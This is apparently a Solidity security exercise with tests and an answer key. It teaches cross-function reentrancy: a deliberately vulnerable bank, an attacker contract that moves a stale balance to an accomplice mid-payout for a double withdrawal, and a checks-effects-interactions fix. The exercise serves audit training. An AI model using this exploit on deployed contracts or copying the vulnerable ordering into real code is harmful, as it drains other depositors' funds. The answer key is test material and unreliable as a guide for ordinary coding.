# Problem 1301: Cross-Function Reentrancy (Exploit, then Fix)

- **Difficulty:** Medium
- **Topics:** reentrancy across functions, shared storage, per-function `nonReentrant`, checks-effects-interactions, low-level `call`, `try`/`catch`, Foundry exploit tests
- **Source:** Original · [SWC-107: Reentrancy](https://swcregistry.io/docs/SWC-107), [Solidity: security considerations (re-entrancy)](https://docs.soliditylang.org/en/latest/security-considerations.html#reentrancy), [Solidity: checks-effects-interactions](https://docs.soliditylang.org/en/latest/security-considerations.html#use-the-checks-effects-interactions-pattern)

## Real-world context

**From job descriptions:** a CertiK audit role asks for candidates "Familiar with classic attack vectors and vulnerabilities such as reentrancy, sandwich attacks, overflow/underflow" ([CertiK: Blockchain Security Expert, Security Audit Track](https://jobs.lever.co/certik/d3b215da-1367-4a98-9fcf-4a63249125da)).

After a first reentrancy finding, teams often add a lock to the one function that was reported. In a
review you then ask a second question: which other function reads or writes the same storage while
that call is in flight? Writing the proof of concept for that second question is a standard audit task.

## Problem

`VulnerableBank1301` (given) keeps ETH balances in `balances`. Its `withdraw()` was already fixed
once: it carries the `nonReentrant` modifier, so the attacker cannot call `withdraw()` again from
inside a payout. But `withdraw()` still sends the ETH before it zeroes the balance, and the bank has a
second function that works on the same mapping and takes no lock:

```text
function withdraw() external nonReentrant {
    uint256 amount = balances[msg.sender];
    if (amount == 0) revert NothingToWithdraw();
    (bool ok,) = msg.sender.call{value: amount}("");   // payout: the recipient runs code here
    if (!ok) revert TransferFailed();
    balances[msg.sender] = 0;                          // balance is still recorded until here
}

function transfer(address to, uint256 amount) external {   // no lock
    if (balances[msg.sender] < amount) revert InsufficientBalance(balances[msg.sender], amount);
    balances[msg.sender] -= amount;
    balances[to] += amount;
}
```

**Part 1, the exploit.** Write `CrossFunctionAttacker1301`. The constructor stores `bank` and
`accomplice` (given). Then:

- `attack()` is `payable`. It stores `msg.value` in `stake`, deposits it into the bank with
  `deposit()` and calls the bank's `withdraw()`.
- `receive()` runs while the bank is paying out. It calls `transfer(accomplice, stake)` on the bank,
  so the stake is credited to the accomplice before the bank zeroes the attacker's entry. If that
  call reverts, `receive()` must not revert: it stores the revert data in `lastFailure` and returns.

The accomplice (an ordinary account) then calls `withdraw()` and collects the same stake a second
time.

**Part 2, the fix.** `FixedBank1301` starts as a copy of the vulnerable bank. Change its `withdraw()`
to follow checks-effects-interactions: zero the caller's balance **before** sending the ETH. A revert
of the send still undoes the zeroing. Keep the lock and leave `transfer` as it is. With the fix the
attacker's re-entrant `transfer` reverts with `InsufficientBalance(0, stake)` and the attack pays
nothing beyond the attacker's own stake.

`deposit()`, the errors, the `balances` mapping, the lock, the `IBank1301` interface and the helper
`BalanceProbe1301` (a depositor that records what the bank says about it during a payout) are given.

## Examples

```text
alice deposits 10 ETH; mallory calls attacker.attack{value: 4 ETH}():
  VulnerableBank1301: receive() moves 4 ETH of credit to the accomplice during the payout
                      attacker 4 ETH, bank 10 ETH, balances(accomplice) = 4 ETH
                      accomplice calls withdraw(): accomplice 4 ETH, bank 6 ETH
                      the books still say alice = 10 ETH: 4 ETH are missing, alice's withdraw()
                      reverts TransferFailed()
  FixedBank1301:      receive() reverts inside the bank with InsufficientBalance(0, 4 ETH)
                      lastFailure holds that error; attacker 4 ETH, bank 10 ETH, alice is whole
```

## Constraints

- Deposits in the tests stay below 2^96 wei. The attacker contract only receives ETH from the bank.

## Hints

1. During the payout `balances[attacker]` still holds the full stake. Which function can move a
   recorded balance to somebody else without sending any ETH?
2. The lock on `withdraw()` only stops calls to functions that use it. `transfer` does not.
3. In the fix, the line that clears the balance moves above the `call`; nothing else changes.

## Starter code

Write your code in [`solidity/src/practice/p1301_cross_function_reentrancy.sol`](../solidity/src/practice/p1301_cross_function_reentrancy.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1301_cross_function_reentrancy.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface IBank1301 {
    function deposit() external payable;
    function withdraw() external;
    function transfer(address to, uint256 amount) external;
    function balances(address account) external view returns (uint256);
}

/// Given: `withdraw` carries a lock, `transfer` does not, and `withdraw` clears the balance after the payout.
contract VulnerableBank1301 {
    error NothingToWithdraw();
    error TransferFailed();
    error Reentrancy();
    error InsufficientBalance(uint256 available, uint256 requested);

    mapping(address => uint256) public balances;
    bool private _locked;

    modifier nonReentrant() {
        if (_locked) revert Reentrancy();
        _locked = true;
        _;
        _locked = false;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
    }

    function transfer(address to, uint256 amount) external {
        uint256 available = balances[msg.sender];
        if (available < amount) revert InsufficientBalance(available, amount);
        balances[msg.sender] = available - amount;
        balances[to] += amount;
    }
}

/// Fix: checks-effects-interactions in `withdraw` (the starter keeps the vulnerable order).
contract FixedBank1301 {
    error NothingToWithdraw();
    error TransferFailed();
    error Reentrancy();
    error InsufficientBalance(uint256 available, uint256 requested);

    mapping(address => uint256) public balances;
    bool private _locked;

    modifier nonReentrant() {
        if (_locked) revert Reentrancy();
        _locked = true;
        _;
        _locked = false;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
    }

    function transfer(address to, uint256 amount) external {
        uint256 available = balances[msg.sender];
        if (available < amount) revert InsufficientBalance(available, amount);
        balances[msg.sender] = available - amount;
        balances[to] += amount;
    }
}

/// Exploit: during the payout of `withdraw`, credit the stake to an accomplice with `transfer`.
contract CrossFunctionAttacker1301 {
    address public immutable bank;
    address public immutable accomplice;
    uint256 public stake;
    bytes public lastFailure;

    constructor(address bank_, address accomplice_) {
        bank = bank_;
        accomplice = accomplice_;
    }

    function attack() external payable {
        revert("Write your solution here");
    }

    receive() external payable {
        revert("Write your solution here");
    }
}

/// Given: an honest depositor that records its own entry in the bank while the bank pays it out.
contract BalanceProbe1301 {
    address public immutable bank;
    uint256 public seenDuringPayout = type(uint256).max;

    constructor(address bank_) {
        bank = bank_;
    }

    function depositAndWithdraw() external payable {
        IBank1301(bank).deposit{value: msg.value}();
        IBank1301(bank).withdraw();
    }

    receive() external payable {
        seenDuringPayout = IBank1301(bank).balances(address(this));
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract CrossFunctionReentrancyTest1301 is Test {
    VulnerableBank1301 internal vulnerable;
    FixedBank1301 internal fixedBank;
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal mallory = makeAddr("mallory");
    address internal accomplice = makeAddr("accomplice");

    function setUp() public {
        vulnerable = new VulnerableBank1301();
        fixedBank = new FixedBank1301();
    }

    function _deposit(address bank, address user, uint256 amount) internal {
        vm.deal(user, amount);
        vm.prank(user);
        IBank1301(bank).deposit{value: amount}();
    }

    /// alice deposits `honest`, then mallory attacks with `stake`.
    function _attack(address bank, uint256 honest, uint256 stake)
        internal
        returns (CrossFunctionAttacker1301 attacker)
    {
        _deposit(bank, alice, honest);
        attacker = new CrossFunctionAttacker1301(bank, accomplice);
        vm.deal(mallory, stake);
        vm.prank(mallory);
        attacker.attack{value: stake}();
    }

    function test_the_lock_on_withdraw_does_not_stop_a_reentrant_transfer() public {
        CrossFunctionAttacker1301 attacker = _attack(address(vulnerable), 10 ether, 4 ether);

        assertEq(attacker.lastFailure().length, 0);
        assertEq(address(attacker).balance, 4 ether);
        assertEq(address(vulnerable).balance, 10 ether);
        assertEq(vulnerable.balances(address(attacker)), 0);
        assertEq(vulnerable.balances(accomplice), 4 ether);
    }

    function test_the_accomplice_cashes_the_same_stake_in_again() public {
        CrossFunctionAttacker1301 attacker = _attack(address(vulnerable), 10 ether, 4 ether);

        vm.prank(accomplice);
        vulnerable.withdraw();

        assertEq(address(attacker).balance + accomplice.balance, 8 ether);
        assertEq(address(vulnerable).balance, 6 ether);
        assertEq(vulnerable.balances(alice), 10 ether);
        assertGt(vulnerable.balances(alice), address(vulnerable).balance);
    }

    function test_the_last_honest_depositor_pays_for_the_double_payout() public {
        _attack(address(vulnerable), 10 ether, 4 ether);
        vm.prank(accomplice);
        vulnerable.withdraw();

        vm.prank(alice);
        vm.expectRevert(VulnerableBank1301.TransferFailed.selector);
        vulnerable.withdraw();
        assertEq(alice.balance, 0);
    }

    function test_the_fixed_bank_rejects_the_reentrant_transfer() public {
        CrossFunctionAttacker1301 attacker = _attack(address(fixedBank), 10 ether, 4 ether);

        assertEq(attacker.lastFailure(), abi.encodeWithSelector(FixedBank1301.InsufficientBalance.selector, 0, 4 ether));
        assertEq(address(attacker).balance, 4 ether);
        assertEq(fixedBank.balances(address(attacker)), 0);
        assertEq(fixedBank.balances(accomplice), 0);
        assertEq(address(fixedBank).balance, 10 ether);

        vm.prank(accomplice);
        vm.expectRevert(FixedBank1301.NothingToWithdraw.selector);
        fixedBank.withdraw();

        vm.prank(alice);
        fixedBank.withdraw();
        assertEq(alice.balance, 10 ether);
        assertEq(address(fixedBank).balance, 0);
    }

    function test_the_fixed_bank_clears_the_balance_before_paying_and_honest_flows_still_work() public {
        BalanceProbe1301 probe = new BalanceProbe1301(address(fixedBank));
        vm.deal(address(this), 5 ether);
        probe.depositAndWithdraw{value: 5 ether}();
        assertEq(probe.seenDuringPayout(), 0);
        assertEq(address(probe).balance, 5 ether);

        _deposit(address(fixedBank), alice, 10 ether);
        vm.prank(alice);
        fixedBank.transfer(bob, 3 ether);
        vm.prank(bob);
        fixedBank.withdraw();
        vm.prank(alice);
        fixedBank.withdraw();
        assertEq(bob.balance, 3 ether);
        assertEq(alice.balance, 7 ether);
        assertEq(address(fixedBank).balance, 0);
    }

    function testFuzz_the_fixed_bank_never_pays_the_attacker_more_than_the_stake(uint96 stake, uint96 honest) public {
        stake = uint96(bound(stake, 1, 1_000 ether));
        honest = uint96(bound(honest, stake, 1_000 ether));
        CrossFunctionAttacker1301 attacker = _attack(address(fixedBank), honest, stake);

        assertEq(address(attacker).balance, stake);
        assertEq(fixedBank.balances(accomplice), 0);
        assertEq(address(fixedBank).balance, honest);
        assertEq(fixedBank.balances(alice), honest);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** `withdraw()` hands control to the recipient while the bank's books are stale. The lock stops
the recipient from re-entering `withdraw()` but not from calling `transfer`, which reads and writes
the same `balances` entry. The attacker moves the stale credit to an accomplice during the payout, the
bank zeroes an entry that is already empty, and the accomplice cashes the credit in again: one stake,
two payouts, and the difference comes out of other depositors' funds (the bank holds less ETH than
the sum of its records). Updating the balance before the external call closes the hole for every
function at once, because there is no stale state left to read. Putting the same lock on `transfer`
would also work but protects only the functions that remember to carry it.

**Solidity concepts:**

- A low-level `call{value: ...}("")` forwards all gas and runs the recipient's `receive()`
  ([address members](https://docs.soliditylang.org/en/latest/types.html#members-of-addresses)).
- Checks-effects-interactions: validate, update storage, then interact
  ([security considerations](https://docs.soliditylang.org/en/latest/security-considerations.html#use-the-checks-effects-interactions-pattern)).
- A modifier lock protects only the functions that use it
  ([function modifiers](https://docs.soliditylang.org/en/latest/contracts.html#function-modifiers)).
- `try`/`catch` with `catch (bytes memory reason)` captures the raw revert data of an external call
  ([try/catch](https://docs.soliditylang.org/en/latest/control-structures.html#try-catch)).
- A revert undoes every state change of the call, including a premature zeroing.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface IBank1301 {
    function deposit() external payable;
    function withdraw() external;
    function transfer(address to, uint256 amount) external;
    function balances(address account) external view returns (uint256);
}

/// Given: `withdraw` carries a lock, `transfer` does not, and `withdraw` clears the balance after the payout.
contract VulnerableBank1301 {
    error NothingToWithdraw();
    error TransferFailed();
    error Reentrancy();
    error InsufficientBalance(uint256 available, uint256 requested);

    mapping(address => uint256) public balances;
    bool private _locked;

    modifier nonReentrant() {
        if (_locked) revert Reentrancy();
        _locked = true;
        _;
        _locked = false;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
    }

    function transfer(address to, uint256 amount) external {
        uint256 available = balances[msg.sender];
        if (available < amount) revert InsufficientBalance(available, amount);
        balances[msg.sender] = available - amount;
        balances[to] += amount;
    }
}

/// Fix: checks-effects-interactions in `withdraw` (the starter keeps the vulnerable order).
contract FixedBank1301 {
    error NothingToWithdraw();
    error TransferFailed();
    error Reentrancy();
    error InsufficientBalance(uint256 available, uint256 requested);

    mapping(address => uint256) public balances;
    bool private _locked;

    modifier nonReentrant() {
        if (_locked) revert Reentrancy();
        _locked = true;
        _;
        _locked = false;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        balances[msg.sender] = 0;
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }

    function transfer(address to, uint256 amount) external {
        uint256 available = balances[msg.sender];
        if (available < amount) revert InsufficientBalance(available, amount);
        balances[msg.sender] = available - amount;
        balances[to] += amount;
    }
}

/// Exploit: during the payout of `withdraw`, credit the stake to an accomplice with `transfer`.
contract CrossFunctionAttacker1301 {
    address public immutable bank;
    address public immutable accomplice;
    uint256 public stake;
    bytes public lastFailure;

    constructor(address bank_, address accomplice_) {
        bank = bank_;
        accomplice = accomplice_;
    }

    function attack() external payable {
        stake = msg.value;
        IBank1301(bank).deposit{value: msg.value}();
        IBank1301(bank).withdraw();
    }

    receive() external payable {
        try IBank1301(bank).transfer(accomplice, stake) {}
        catch (bytes memory reason) {
            lastFailure = reason;
        }
    }
}

/// Given: an honest depositor that records its own entry in the bank while the bank pays it out.
contract BalanceProbe1301 {
    address public immutable bank;
    uint256 public seenDuringPayout = type(uint256).max;

    constructor(address bank_) {
        bank = bank_;
    }

    function depositAndWithdraw() external payable {
        IBank1301(bank).deposit{value: msg.value}();
        IBank1301(bank).withdraw();
    }

    receive() external payable {
        seenDuringPayout = IBank1301(bank).balances(address(this));
    }
}
```

Full tested solution: [`solidity/src/solutions/p1301_cross_function_reentrancy.sol`](../solidity/src/solutions/p1301_cross_function_reentrancy.sol)

</details>
